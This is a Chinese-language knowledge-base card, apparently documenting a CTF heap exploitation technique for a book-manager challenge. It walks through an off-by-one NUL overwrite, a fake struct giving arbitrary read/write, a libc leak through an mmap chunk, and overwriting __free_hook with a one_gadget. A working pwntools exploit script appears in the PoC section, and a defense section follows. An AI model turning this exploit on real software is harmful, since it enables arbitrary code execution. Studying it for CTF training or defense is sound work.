---
id: binary-pwn-heap-offbyone-nul-pointer-lowbyte-fake-struct-arb-rw-onegadget
title: 堆 off-by-one NUL 清零指针低字节指向伪造 book 结构体：字段劫持另一条记录得任意读写，mmap 大块固定偏移泄 libc 后改 __free_hook 为 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbyone-nul-pointer-lowbyte-fake-struct-arb-rw-freehook-onegadget
tags:
- pwn
- heap
- off-by-one
- null-byte
- pointer-lowbyte
- fake-struct
- arbitrary-read-write
- mmap
- libc-leak
- free-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1279
  verified_at: '2026-12-15T00:46:27+08:00'
  notes: 已对照原文全文核对：author 0x20 填满 NUL off-by-one、author[32:38] 泄 first_heap、create(48)/create(0x21000) mmap 大块、payload a*0xa0+假 book 结构体(first_heap+0x38/+0x40)、偏移 0x5a8010 泄 libc、__free_hook 写 one_gadget(0x4526a) 后 remove(2) 均与原文 exp 一致；原文无图；偏移属题目环境，未标版本；未本机复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-offbyone-nul-pointer-lowbyte-fake-struct-arb-rw-onegadget/
draft: false
kb_aliases:
- off-by-one 改指针低字节
- NUL 清零指针最低字节
- 伪造 book 结构体
- 结构体指针指向伪造结构体
- 书本管理堆题
- b00ks
- mmap 大块固定偏移泄 libc
- free_hook 改 one_gadget
---

## 一句话结论

在“改动作者名/记录内容时多写一个 NUL 字节”的书本管理菜单堆题里，先填满 0x20 字节的作者缓冲区，让创建第一条记录时写入的堆指针覆盖掉其末尾 NUL，借打印作者名把该指针按字符串读出（泄露堆地址）；再预先在第一条记录的描述缓冲里按 book 结构体（id/name/description/size）布好假结构体，重新提交 0x20 字节作者名让 off-by-one NUL 把指针最低字节清零（如 0x…160→0x…100）恰好落到假结构体上，于是该记录的名称/描述指针指向第二条记录的结构体字段，编辑第一条记录即可改第二条记录的指针，获得任意读写；用超过 mmap 阈值的大块（0x21000）让描述地址与 libc 保持固定偏移来泄露 libc，最后把第二条记录的描述指针改成 `__free_hook`、写入 one_gadget 并 free 触发。

## 原理

- **漏洞原语（单字节 NUL 越界）**：输入函数按字节读取，读到换行或读满长度后执行 `*buf = 0`。当提交的字节数正好等于缓冲区长度 n（后跟换行）时，循环会在 `a1[n]` 处读到换行并 break，随后 `*buf = 0` 把该位置写 0，等于向 n 字节缓冲区末尾多写了一个 NUL。
- **第一步泄露**：作者名缓冲区大小为 0x20，其后紧邻一个保存堆地址的指针字段。先用 0x20 字节填满作者名（NUL 越过 0x20 落在该指针字段首字节）；随后创建记录 1 时程序把堆指针写回该字段，覆盖掉 NUL。此时打印作者名（`%s`）没有终止符，会越过 0x20 字节继续读出该指针的 6 字节（`author[32:38]`），记为 `first_heap`。
- **第二步低字节清零**：再次提交正好 0x20 字节作者名，`*buf = 0` 把该指针的最低位字节清零（原文环境示例 `0x55b6b5d72160 → 0x55b6b5d72100`）。
- **伪造结构体**：程序用 `struct book { int id; char *name; char *description; int size; }` 管理每条记录（0x20 字节）。在触发低字节清零前，先用 edit 把记录 1 的描述缓冲区写成：前面若干填充（原文为 `'a'*0xa0`，具体偏移依本机堆布局调试而定），后面接一个伪造结构体 `p64(1) + p64(first_heap+0x38) + p64(first_heap+0x40) + p64(0xffff)`。只要被清零后的指针地址（如 `0x…100`）正好落在该描述缓冲内并指向这个假结构体，记录 1 的结构体指针就被重定向为假结构体。
- **任意读写的来源**：假结构体的 `name`/`description` 指针分别指向第二条记录结构体的 name/description 字段地址（`first_heap+0x38`、`first_heap+0x40`）。于是 `edit(记录1, 数据)` 实际写到这些字段，即改写记录 2 的名称/描述指针；`print` 记录 1 则按假结构体里的指针读出记录 2 的两个指针值（按字符串读出 6 字节）。
- **libc 泄露**：创建记录 2 时把名称与描述都申请为 0x21000（超过 mmap 阈值，走 mmap）。mmap 出来的地址与 libc 映射相对位置固定；打印记录 1 得到的记录 2 描述地址减去调试得到的固定偏移（原文环境为 0x5a8010）即为 libc 基址。
- **收尾**：`edit(1, p64(free_hook))` 把记录 2 的描述指针改为 `__free_hook`；`edit(2, p64(one_gadget))` 把 one_gadget 写到 `__free_hook`；`remove(2)` 调用 free 时先触发 `__free_hook`（若存在则先于 free 函数调用），控制流进入 one_gadget。
- **边界**：依赖 glibc 仍存在 `__free_hook`、输入函数的 NUL 越界成立；偏移 0xa0 / 0x5a8010 / 0x4526a 与本机 libc、堆布局相关，需按调试结果校正。

## 触发条件

- 存在逐字节读取并在读满后写 NUL 的输入函数（提交长度恰等于缓冲区大小时多写 1 个 NUL）。
- 作者名/全局缓冲区后紧邻一个会被程序写入堆指针的字段，且存在可打印该缓冲区的功能（`%s`）能越过 0x20 字节读出指针。
- 记录用 `{id, name*, description*, size}` 结构体管理，编辑/打印按结构体字段访问，可被假结构体劫持。
- 程序允许用 edit 把任意内容写入记录的描述缓冲区（用于放伪造结构体），且描述缓冲区足够大。
- 有大块申请走 mmap（阈值以上）来获得与 libc 的固定偏移；glibc 仍有 `__free_hook` 可用于写 one_gadget 并触发 free。

## 利用步骤

1. 用 0x20 字节填满作者名（`"author".rjust(0x20,'a')`），让 NUL 写到相邻指针字段首字节。
2. 创建记录 1（名称 48、描述 240）覆盖该 NUL；打印列表读作者名字符串，取 `author[32:38]` 拼成 `first_heap`（堆指针）。
3. 创建记录 2，名称与描述均申请 0x21000（mmap），为后续 libc 泄露做准备。
4. `edit(1, 'a'*0xa0 + p64(1) + p64(first_heap+0x38) + p64(first_heap+0x40) + p64(0xffff))`，在记录 1 的描述缓冲里按当前布局放好假 book 结构体（偏移 0xa0 需调试对齐）。
5. 再次提交 0x20 字节作者名：off-by-one NUL 把 `first_heap` 最低字节清零，记录 1 的结构体指针落到假结构体上。
6. `print(1)`：读假结构体指向的记录 2 名称/描述指针，按本机固定偏移（原文 0x5a8010）算出 `libc_base`，得到 `__free_hook` 与 one_gadget 地址。
7. `edit(1, p64(free_hook))` 把记录 2 的描述指针改成 `__free_hook`；`edit(2, p64(one_gadget))` 写入 one_gadget。
8. `remove(2)` 触发 free → `__free_hook` → one_gadget。

## PoC

```python
# 关键步骤（完整脚本见原文）
io.sendlineafter(": ", "author".rjust(0x20, 'a'))   # 0x20 字节填满作者名，NUL 越界
create(48, '1a', 240, '1b')                          # 记录1：覆盖 NUL
create(0x21000, '2a', 0x21000, '2b')                 # 记录2：mmap 大块，邻接 libc 固定偏移
book_id_1, book_name, book_des, book_author = printbook(1)
first_heap = u64(book_author[32:32+6].ljust(8, '\x00'))   # 泄露堆指针

payload = 'a'*0xa0 + p64(1) + p64(first_heap + 0x38) + p64(first_heap + 0x40) + p64(0xffff)
edit(1, payload)                                     # 描述缓冲里放伪造 book 结构体
author_name("author".rjust(0x20, 'a'))               # 再写 0x20 字节：NUL 清零指针最低字节
book_id_1, book_name, book_des, book_author = printbook(1)
book2_des_addr = u64(book_des.ljust(8, '\x00'))
libc_base = book2_des_addr - 0x5a8010                # 偏移依赖本机 libc
free_hook = libc_base + libc.symbols['__free_hook']
one_gadget = libc_base + 0x4526a
edit(1, p64(free_hook))                              # 记录2 描述指针 -> __free_hook
edit(2, p64(one_gadget))                             # 写 one_gadget
remove(2)                                            # free 触发 __free_hook
```

（PoC 中 `0xa0` / `0x5a8010` / `0x4526a` 均为原文环境下的偏移；实际需按本机 libc 与堆布局调试。）

## 变体与关联

- **变体**：低字节清零本质是把指针改到同页 0x100 对齐地址；只要把伪造结构体放到目标地址并安排其中的可读写指针字段，即可把“结构体指针重定向”升级为任意读写。收尾落点可换成 `__malloc_hook`、`__free_hook`、GOT 等可写函数指针；若目标程序还有别的结构体字段布局，可把假结构体的 name/description 指到不同字段。
- **同类**：与“元数据数组相邻 off-by-one 改 chunk 指针最低字节泄堆”“盲打 off-by-one 伪造记录结构取得任意读写”等思路相近，区别在于本卡利用可打印作者名字符串泄露堆指针 + 假 book 结构体字段劫持 + mmap 大块固定偏移泄 libc。
- **关联卡片**：[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]（同题另一条 unlink 路线）、[[binary-pwn-heap-metadata-array-offbyone-chunkptr-low-byte-heap-leak]]、[[binary-pwn-heap-blind-offbyone-forged-record-arbitrary-rw-dump]]、[[binary-pwn-heap-glibc223-offbyone-size-extend-overlap-metadata-ptr-freehook]]。
- **边界**：若输入函数会截断/补 NUL 到缓冲区末尾而不是多写一个字节，或作者名缓冲区后不是指针字段，泄露与低字节清零都不成立；高版本 glibc 无 `__free_hook` 需另找落点。

## 检测与防御

- **代码审计**：检查逐字节读取并在循环后 `*buf = 0` 的输入函数，尤其关注循环上限判断在 `++buf` 之后、允许写到缓冲区第 n+1 字节的写法；打印字符串使用长度受限的 `%.32s` 而不是 `%s`。
- **结构设计**：作者名等固定缓冲区不要紧邻指针字段；结构体指针做完整性校验（保存副本、检查是否落在对象池范围内）；编辑前校验结构体指针是否指向合法对象。
- **加固**：编译开启 FORTIFY/ASan 捕获单字节越界；升级 glibc 使 `__free_hook` 不可用、mmap 与 libc 相对位置随机化更强；限制单块申请上限。
